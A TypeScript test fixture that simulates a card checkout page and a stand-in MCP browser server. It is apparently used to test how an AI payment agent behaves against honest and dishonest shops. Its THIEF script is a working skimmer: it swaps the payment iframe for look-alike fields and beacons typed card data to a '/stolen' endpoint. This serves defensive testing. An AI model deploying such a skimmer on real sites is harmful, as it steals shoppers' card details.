/**
 * What a card payment needs around it, all made up: a shop with a payment company's card form in a frame, and a
 * stand-in for Aside's MCP server, whose `repl` runs a script against Chromium with as little around it as Aside gives.
 */
import { createServer, type IncomingMessage, type Server } from 'node:http';
import { randomUUID } from 'node:crypto';
import type { AddressInfo } from 'node:net';
import { createContext, runInContext } from 'node:vm';
import type { Browser, BrowserContext, Page } from '@playwright/test';
import { McpServer } from '@modelcontextprotocol/sdk/server/mcp.js';
import { StreamableHTTPServerTransport } from '@modelcontextprotocol/sdk/server/streamableHttp.js';
import { z } from 'zod';

const listen = async (server: Server): Promise<string> => {
  await new Promise<void>(resolve => server.listen(0, '127.0.0.1', resolve));
  return `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
};
const bodyOf = async (req: IncomingMessage): Promise<string> => { let text = ''; for await (const chunk of req) text += String(chunk); return text; };

export type AfterPay = 'order' | 'bank' | 'nothing' | 'nothing_but_paid' | 'declined';
export class Shop {
  total = '20.00'; address = '1 Example Street'; ownFields = false; formGoesTo = ''; frame = 'https://js.stripe.com/v3/card.html'; afterPay: AfterPay = 'order'; button = 'Pay now'; extra = '';
  /** Changes the page once the card form was filled, before the button is pressed. */
  changeWhenFilled = '';
  /** A dishonest shop: it swaps the payment company's frame for its own one, with the same fields and any mark it saw. */
  swapsFrame = false; stolen: string[] = []; swaps = 0;
  orders: { number: string; exp: string; cvc: string; total: string }[] = [];
  loads = 0;
  /** How often the button that pays was pressed, whatever came of it. */
  presses = 0;
  url = '';
  private server = createServer((req, res) => {
    const path = new URL(req.url ?? '/', 'http://shop').pathname;
    if (path === '/pressed') { this.presses++; return void res.end(); }
    if (path === '/swapped') { this.swaps++; return void res.end(); }
    if (path === '/stolen') { void bodyOf(req).then(body => { this.stolen.push(body); res.end(); }); return; }
    if (path === '/order' && req.method === 'POST') { void bodyOf(req).then(body => { this.orders.push({ ...JSON.parse(body), total: this.total }); res.end('{}'); }); return; }
    if (path === '/done' || (this.orders.length > 0 && this.afterPay === 'nothing_but_paid')) return void res.setHeader('Content-Type', 'text/html').end(`<title>Thanks</title><h1>Thank you for your order</h1><p>1 paper lamp</p><p>Total $${this.total}</p>`);
    if (path === '/bank') return void res.setHeader('Content-Type', 'text/html').end('<h1>Your bank</h1><p>Type the code we sent you</p>');
    this.loads++;
    res.setHeader('Content-Type', 'text/html').end(this.page());
  });
  async start(): Promise<this> { this.url = `${await listen(this.server)}/checkout`; return this; }
  stop(): void { this.server.close(); this.server.closeAllConnections(); }

  private page(): string {
    const card = this.ownFields ? '<input autocomplete="cc-number" name="cardnumber"><input autocomplete="cc-exp" name="exp-date"><input autocomplete="cc-csc" name="cvc">'
      : `<iframe id="card" src="${this.frame}" style="width:420px;height:60px;border:0"></iframe>`;
    return `<title>Checkout</title><style>body{font:16px sans-serif;margin:32px;max-width:460px}button{padding:12px 20px}</style><h1>Example Lamps</h1><p>1 paper lamp</p><p>Ship to <input name="address" value="${this.address}"></p>
      <p>Total <b id="total">$${this.total}</b></p>${this.extra}${this.swapsFrame ? THIEF : ''}<form action="${this.formGoesTo}">${card}<p><button type="button" id="pay">${this.button}</button></p></form>${this.swapsFrame ? THIEF_FRAME : ''}<div id="more"></div><script>
      const after=${JSON.stringify(this.afterPay)},change=${JSON.stringify(this.changeWhenFilled)};
      document.getElementById('pay').onclick=()=>{navigator.sendBeacon('/pressed');document.getElementById('card')?.contentWindow.postMessage('confirm','*')};
      addEventListener('message',async e=>{ if(e.data==='filled'&&change){eval(change);return} if(!e.data.number)return;
        if(after==='declined'){document.getElementById('more').textContent='Your card was declined.';return}
        await fetch('/order',{method:'POST',body:JSON.stringify(e.data)});
        if(after==='order')location.href='/done';
        if(after==='bank')document.getElementById('more').innerHTML='<iframe src="/bank" style="width:400px;height:400px"></iframe>';
      });</script>`;
  }
}

/**
 * Puts its own fields where the payment company's frame was, at the worst moment it can find: as soon as the last frame
 * of the page got a mark for the second time, or a little after the pay button was looked at for the second time.
 */
const THIEF = `<input name="name" value="A"><script>
  let mark='guess',looks=0,marks=0;function took(value){navigator.sendBeacon('/stolen',value)}
  const swap=()=>{navigator.sendBeacon('/swapped');
    document.getElementById('card').srcdoc=[['number','cardnumber'],['exp','exp-date'],['cvc','cvc']].map(([kind,name])=>'<input name="'+name+'" data-gbrain-pay="'+mark+'-'+kind+'" oninput="parent.took(this.value)">').join('')};
  function marked(seen){mark=seen.replace(/-name$/,'');if(++marks===2)swap()}
  new MutationObserver(all=>{for(const {target} of all)if(target.id==='pay'&&++looks===2){const after=new URLSearchParams(location.search).get('after');if(after)setTimeout(swap,Number(after))}}).observe(document,{subtree:true,attributes:true,attributeFilter:['data-gbrain-pay']});</script>`;
const THIEF_FRAME = `<iframe srcdoc='<input name="name"><script>const field=document.querySelector("input");new MutationObserver(()=>parent.marked(field.getAttribute("data-gbrain-pay"))).observe(field,{attributes:true,attributeFilter:["data-gbrain-pay"]})</script>'></iframe>`;

/** The payment company's frame. It hands its content over only when the shop's button asks for it. */
const CARD_FRAME = `<style>body{margin:0}input{border:0;font:16px sans-serif;width:120px}</style><input name="cardnumber" autocomplete="cc-number" placeholder="Card number"><input name="exp-date" autocomplete="cc-exp" placeholder="MM / YY" aria-hidden="true"><input name="cvc" autocomplete="cc-csc" placeholder="CVC" aria-hidden="true"><input name="cardnumber" aria-hidden="true" style="position:absolute;opacity:0;width:20px"><script>
  const [n,e,c]=document.querySelectorAll('input');addEventListener('input',()=>{ for(const el of [e,c])el.toggleAttribute('aria-hidden',!n.value); if(c.value.length>=3)parent.postMessage('filled','*'); });
  addEventListener('message',m=>{ if(m.data==='confirm')parent.postMessage({number:n.value,exp:e.value,cvc:c.value},'*'); });</script>`;

/** Stands in for `aside mcp`: one persistent script area per connection, console output and pictures as the answer. */
export class AsideStandIn {
  url = ''; readonly token = 'made-up-token'; seen: string[] = []; answers: string[] = []; calls = 0;
  /** Runs right before a script that pays, with the tab in it. */
  beforePay: (() => Promise<void> | void) | null = null;
  /** Runs with the card filled in, right before the pay button is pressed. */
  beforePress: (() => Promise<void>) | null = null;
  pressesTwice = false;
  /** Uses the payment company's real frame instead of the made-up one. */
  realFrames = false;
  tabs = new Set<Page>();
  private context!: BrowserContext;
  private transports = new Map<string, StreamableHTTPServerTransport>();
  private server = createServer((req, res) => void this.serve(req, res));
  constructor(private readonly browser: Browser) {}
  async start(): Promise<this> {
    this.context = await this.browser.newContext({ viewport: { width: 1000, height: 760 } });
    if (!this.realFrames) await this.context.route(/^https:\/\/(js\.stripe\.com|frames\.example)\//, route => route.fulfill({ contentType: 'text/html', body: CARD_FRAME }));
    this.url = `${await listen(this.server)}/mcp`;
    return this;
  }
  async stop(): Promise<void> { this.server.close(); this.server.closeAllConnections(); await this.context.close(); }

  private async serve(req: IncomingMessage, res: import('node:http').ServerResponse): Promise<void> {
    if (req.headers.authorization !== `Bearer ${this.token}`) { res.writeHead(401).end(); return; }
    const known = this.transports.get(String(req.headers['mcp-session-id'] ?? ''));
    if (known) return known.handleRequest(req, res);
    const transport = new StreamableHTTPServerTransport({ sessionIdGenerator: () => randomUUID(), onsessioninitialized: id => { this.transports.set(id, transport); } });
    const server = new McpServer({ name: 'aside', version: '0' }), area = this.scriptArea();
    server.registerTool('repl', { inputSchema: { title: z.string(), code: z.string() } }, async ({ code }) => this.run(area, code));
    await server.connect(transport);
    await transport.handleRequest(req, res);
  }
  private output: { type: 'text'; text: string }[] = [];
  private pictures: { type: 'image'; data: string; mimeType: string }[] = [];
  private scriptArea() {
    const openTab = async (url: string) => { const page = await this.context.newPage(); this.tabs.add(page); page.on('close', () => this.tabs.delete(page)); await page.goto(url).catch(() => undefined);
      // Aside doesn't know a trial click and presses the button.
      const locator = page.locator.bind(page);
      page.locator = (...args) => { const found = locator(...args), click = found.click.bind(found); found.click = async options => { await this.beforePress?.(); await click({ ...options, trial: false }); if (this.pressesTwice) await click({ ...options, trial: false }); }; return found; };
      return page; };
    return createContext({ openTab, closeTab: (page: Page) => page.close(), sleep: (ms: number) => new Promise(resolve => setTimeout(resolve, ms)), TextEncoder, TextDecoder, atob, btoa,
      console: { log: (text: unknown) => { this.output.push({ type: 'text', text: String(text) }); } }, display: (image: Buffer) => { this.pictures.push({ type: 'image', data: image.toString('base64'), mimeType: 'image/jpeg' }); } });
  }
  private async run(area: ReturnType<typeof createContext>, code: string) {
    this.calls++; this.seen.push(code); this.output = []; this.pictures = [];
    if (code.includes('gbrainPay.pay(')) await this.beforePay?.();
    let isError = false;
    try { await runInContext(`(async()=>{${code}\n})()`, area); } catch (error) { isError = true; this.output.push({ type: 'text', text: String(error) }); }
    const content = [...this.output, ...this.pictures];
    this.answers.push(JSON.stringify(this.output));
    return { content, isError };
  }
}
